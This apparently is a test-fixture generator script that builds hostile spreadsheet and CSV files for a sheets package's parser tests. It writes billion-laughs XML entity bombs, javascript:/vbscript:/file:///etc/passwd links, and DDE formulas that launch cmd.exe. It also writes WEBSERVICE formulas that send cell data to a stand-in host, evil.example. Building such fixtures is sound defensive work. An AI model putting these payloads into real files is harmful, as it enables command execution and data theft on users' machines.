// Builds the small hostile xlsx/csv files of this folder.
// Run from office/packages/sheets: node test/fixtures/malicious/make.mjs
// Big files (100k rows, many sheets, zip bombs) are made inside the tests.
import fs from 'node:fs'
import JSZip from 'jszip'
import ExcelJS from 'exceljs'
import { BILLION_LAUGHS_DTD, SVG_SCRIPT } from './payloads.mjs'

const dir = new URL('.', import.meta.url).pathname
const base = fs.readFileSync(new URL('../budget_openpyxl.xlsx', import.meta.url))
const write = (name, data) => fs.writeFileSync(dir + name, data)

async function variant(name, fn) {
  const z = await JSZip.loadAsync(base)
  await fn(z)
  write(name, await z.generateAsync({ type: 'nodebuffer', compression: 'DEFLATE' }))
}

await variant('billion-laughs.xlsx', async (z) => {
  const x = await z.file('xl/worksheets/sheet1.xml').async('string')
  const i = x.indexOf('?>') + 2
  z.file('xl/worksheets/sheet1.xml', x.slice(0, i) + BILLION_LAUGHS_DTD + x.slice(i))
})

await variant('billion-laughs-sst.xlsx', async (z) => {
  z.file('xl/sharedStrings.xml', `<?xml version="1.0"?>${BILLION_LAUGHS_DTD}<sst xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><si><t>&lol9;</t></si></sst>`)
})

// Links to javascript:/vbscript:/file:, DDE and external formulas, a long string, a picture that is an SVG with script.
const wb = new ExcelJS.Workbook()
const ws = wb.addWorksheet('Böse')
ws.getCell('A1').value = { text: 'js', hyperlink: 'javascript:window.__pwned=1' }
ws.getCell('A2').value = { text: 'vb', hyperlink: 'vbscript:msgbox(1)' }
ws.getCell('A3').value = { text: 'file', hyperlink: 'file:///etc/passwd' }
ws.getCell('A4').value = { text: 'gut', hyperlink: 'https://chuk.chat/gut' }
ws.getCell('B1').value = { formula: "cmd|' /C calc'!A0" }
ws.getCell('B2').value = { formula: 'MSEXCEL|\'\\..\\..\\Windows\\System32\\cmd.exe /c calc\'!A0' }
ws.getCell('B3').value = { formula: 'WEBSERVICE("https://evil.example/?"&A4)' }
ws.getCell('B4').value = { formula: 'SUM(1,2)' }
ws.getCell('B5').value = { formula: 'HYPERLINK("javascript:alert(1)","x")' }
ws.getCell('C1').value = 'x'.repeat(40000)
ws.getCell('C2').value = { formula: '1+' + '1+'.repeat(5000) + '1' }
const svgId = wb.addImage({ buffer: Buffer.from(SVG_SCRIPT), extension: 'png' })
ws.addImage(svgId, 'D1:E4')
write('javascript-link.xlsx', Buffer.from(await wb.xlsx.writeBuffer()))

write('dde.csv', "Name;Wert\nDDE;=cmd|' /C calc'!A0\nDDE2;@SUM(1+1)*cmd|' /C calc'!A0\nWeb;=WEBSERVICE(\"https://evil.example\")\nLink;=HYPERLINK(\"http://evil.example\";\"klick\")\nSumme;=1+2\nMinus;-5\nTel;+49 30 1234\n")
write('malformed.xlsx', base.subarray(0, Math.floor(base.length / 2)))
write('not-a-zip.xlsx', 'a;b\n1;2\n')
console.log('ok')
